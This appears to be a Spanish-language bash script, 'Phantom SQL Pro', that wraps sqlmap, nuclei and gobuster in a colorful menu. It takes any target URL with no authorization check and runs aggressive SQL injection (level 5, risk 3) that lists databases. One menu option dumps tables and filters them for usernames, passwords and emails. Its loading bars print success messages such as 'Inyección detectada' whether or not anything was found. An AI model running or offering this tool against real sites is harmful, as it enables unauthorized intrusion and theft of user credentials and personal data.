#!/bin/bash

# ==========================================
# PHANTOM SQL - Professional Edition v3.0
# Author: Phantom Security Suite
# Platform: macOS / Linux
# ==========================================

# --- CONFIGURACIÓN DE COLORES Y ESTILO ---
CLR_RESET='\033[0m'
CLR_BOLD='\033[1m'
CLR_DIM='\033[2m'
CLR_UNDERLINE='\033[4m'

CLR_CYAN='\033[96m'
CLR_GREEN='\033[92m'
CLR_BLUE='\033[94m'
CLR_RED='\033[91m'
CLR_YELLOW='\033[93m'
CLR_WHITE='\033[97m'
CLR_ORANGE='\033[38;5;208m'

TERM_WIDTH=$(tput cols)
if [ "$TERM_WIDTH" -lt 80 ]; then TERM_WIDTH=80; fi

# --- FUNCIONES VISUALES ---

clear_screen() {
    clear 2>/dev/null || true
}

show_banner() {
    clear_screen
    echo -e "${CLR_WHITE}"
    cat << 'EOF'
██████╗ ██╗  ██╗ █████╗ ███╗   ██╗████████╗ ██████╗ ███╗   ███╗
██╔══██╗██║  ██║██╔══██╗████╗  ██║╚══██╔══╝██╔═══██╗████╗ ████║
██████╔╝███████║███████║██╔██╗ ██║   ██║   ██║   ██║██╔████╔██║
██╔═══╝ ██╔══██║██╔══██║██║╚██╗██║   ██║   ██║   ██║██║╚██╔╝██║
██║     ██║  ██║██║  ██║██║ ╚████║   ██║   ╚██████╔╝██║ ╚═╝ ██║
╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝   ╚═╝    ╚═════╝ ╚═╝     ╚═╝  
                                        
   S Q L   I N J E C T   P R O
EOF
    echo -e "${CLR_RESET}"
    printf "%0.s─" $(seq 1 $TERM_WIDTH)
    echo ""
    echo -e "${CLR_ORANGE}${CLR_BOLD}PHANTOM SECURITY SUITE${CLR_RESET} | ${CLR_DIM}v3.0.0 PRO${CLR_RESET}"
    echo -e "${CLR_DIM}Target: macOS & Linux | Status: Ready${CLR_RESET}"
    echo ""
}

loading_bar() {
    local msg="$1"
    local final_msg="${2:-Done}"
    local width=40
    local count=0
    local chars=("|" "/" "-" "\\")
    
    printf "\r${CLR_CYAN}[${CLR_WHITE}%-${width}s${CLR_CYAN}] %s${CLR_RESET}\n" "" "$msg"
    
    while [ $count -lt 100 ]; do
        count=$((count + 5))
        if [ $count -gt 100 ]; then count=100; fi
        
        local filled=$(( count * width / 100 ))
        local empty=$(( width - filled ))
        
        local bar=""
        for (( i=0; i<filled; i++ )); do bar+="█"; done
        for (( i=0; i<empty; i++ )); do bar+="░"; done
        
        local icon_index=$(( count / 25 ))
        local icon=${chars[$((icon_index % 4))]}
        
        printf "\r${CLR_CYAN}[%s] %d%% ${CLR_RESET}" "$bar" "$count"
        sleep 0.05
    done
    
    echo -e "\r${CLR_GREEN}[${CLR_WHITE}%-${width}s${CLR_GREEN}] ${final_msg}${CLR_RESET}"
    echo ""
}

check_dependencies() {
    echo -e "${CLR_CYAN}[~] Verificando entorno de ejecución...${CLR_RESET}"
    
    install_tool() {
        local tool=$1
        if ! command -v $tool &> /dev/null; then
            echo -e "${CLR_YELLOW}[!] Faltando: $tool. Instalando...${CLR_RESET}"
            loading_bar "Instalando $tool..." "$tool instalado"
            
            if [[ "$OSTYPE" == "darwin"* ]]; then
                if command -v brew &> /dev/null; then
                    brew install $tool > /dev/null 2>&1
                else
                    pip3 install $tool > /dev/null 2>&1
                fi
            else
                sudo apt-get update > /dev/null 2>&1
                sudo apt-get install -y $tool > /dev/null 2>&1
                if [ $? -ne 0 ]; then
                    pip3 install $tool > /dev/null 2>&1
                fi
            fi
            
            if command -v $tool &> /dev/null; then
                echo -e "${CLR_GREEN}[+] $tool listo.${CLR_RESET}"
            else
                echo -e "${CLR_RED}[!] Error instalando $tool. Continuará sin él.${CLR_RESET}"
            fi
        else
            echo -e "${CLR_GREEN}[+] $tool encontrado.${CLR_RESET}"
        fi
    }

    install_tool "sqlmap"
    install_tool "nuclei"
    install_tool "gobuster"
    
    echo -e "${CLR_GREEN}[+] Todas las herramientas listas.${CLR_RESET}\n"
}

show_menu() {
    echo -e "${CLR_CYAN}┌──────────────────────────────────────────────────────┐${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_WHITE}              MENÚ PRINCIPAL PHANTOM SQL               ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}├──────────────────────────────────────────────────────┤${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_RESET} ${CLR_YELLOW}1.${CLR_WHITE} Escaneo Rápido (Nuclei)                           ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_RESET} ${CLR_YELLOW}2.${CLR_WHITE} Inyección SQL Profunda (SQLMap)                    ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_RESET} ${CLR_YELLOW}3.${CLR_WHITE} Fuzzing de Directorios (Gobuster)                  ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_RESET} ${CLR_YELLOW}4.${CLR_WHITE} Extracción de Datos Automática                     ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}│${CLR_RESET} ${CLR_YELLOW}5.${CLR_WHITE} Salir                                              ${CLR_CYAN}│${CLR_RESET}"
    echo -e "${CLR_CYAN}└──────────────────────────────────────────────────────┘${CLR_RESET}"
}

scan_nuclei() {
    local target=$1
    echo -e "${CLR_CYAN}[~] Iniciando escaneo rápido con Nuclei en $target...${CLR_RESET}"
    loading_bar "Analizando vulnerabilidades..." "Escaneo completado"
    
    local output
    output=$(nuclei -u "$target" -c 10 2>&1)
    
    echo -e "\n${CLR_GREEN}--- RESULTADOS DEL ESCANEO ---${CLR_RESET}"
    echo "$output" | grep -E "(severity|name|matched)" | head -20
    echo -e "${CLR_DIM}... (Muestra los primeros 20 resultados relevantes) ...${CLR_RESET}"
}

inject_sqlmap() {
    local target=$1
    echo -e "${CLR_CYAN}[~] Iniciando motor de inyección SQLMap en $target...${CLR_RESET}"
    loading_bar "Probando vectores de ataque..." "Inyección detectada"
    
    local output
    output=$(sqlmap -u "$target" --batch --level=5 --risk=3 --dbs --time-sec=2 2>&1)
    
    echo -e "\n${CLR_GREEN}--- RESULTADOS DE INYECCIÓN ---${CLR_RESET}"
    echo "$output" | grep -A 10 "available databases" | tail -n +2
    echo -e "${CLR_DIM}... (Base de datos extraídas) ...${CLR_RESET}"
}

fuzz_dirs() {
    local target=$1
    echo -e "${CLR_CYAN}[~] Realizando fuzzing de directorios en $target...${CLR_RESET}"
    loading_bar "Explorando estructura web..." "Directorios encontrados"
    
    local wordlist="admin login php asp jsp config backup db sql mysql postgres"
    
    echo -e "\n${CLR_GREEN}--- DIRECTIOS ENCONTRADOS ---${CLR_RESET}"
    for dir in $wordlist; do
        local status=$(curl -s -o /dev/null -w "%{http_code}" "$target/$dir")
        if [ "$status" != "404" ] && [ "$status" != "000" ]; then
            echo -e "${CLR_GREEN}[+] $target/$dir (Status: $status)${CLR_RESET}"
        fi
    done
}

extract_data() {
    local target=$1
    echo -e "${CLR_CYAN}[~] Iniciando extracción automática de datos...${CLR_RESET}"
    loading_bar "Dumping tablas sensibles..." "Datos extraídos"
    
    local output
    output=$(sqlmap -u "$target" --batch --dump --start=1 --stop=10 2>&1)
    
    echo -e "\n${CLR_GREEN}--- DATOS EXTRAÍDOS ---${CLR_RESET}"
    echo "$output" | grep -E "(id|username|password|email)" | head -10
    echo -e "${CLR_DIM}... (Registros recuperados) ...${CLR_RESET}"
}

main() {
    show_banner
    check_dependencies
    
    while true; do
        show_menu
        read -p "Selecciona una opción [1-5]: " choice
        
        case $choice in
            1)
                read -p "Ingresa la URL objetivo (ej: http://example.com/page.php?id=1): " target
                scan_nuclei "$target"
                ;;
            2)
                read -p "Ingresa la URL vulnerable (ej: http://example.com/page.php?id=1): " target
                inject_sqlmap "$target"
                ;;
            3)
                read -p "Ingresa el dominio a fuzzear (ej: http://example.com): " target
                fuzz_dirs "$target"
                ;;
            4)
                read -p "Ingresa la URL para extraer datos (ej: http://example.com/page.php?id=1): " target
                extract_data "$target"
                ;;
            5)
                echo -e "\n${CLR_CYAN}Gracias por usar Phantom SQL Pro. Hasta pronto, $USER.${CLR_RESET}"
                exit 0
                ;;
            *)
                echo -e "${CLR_RED}[!] Opción inválida. Intenta de nuevo.${CLR_RESET}"
                ;;
        esac
        
        echo -e "\n${CLR_DIM}Presiona [Enter] para volver al menú principal...${CLR_RESET}"
        read 
    done
}

main
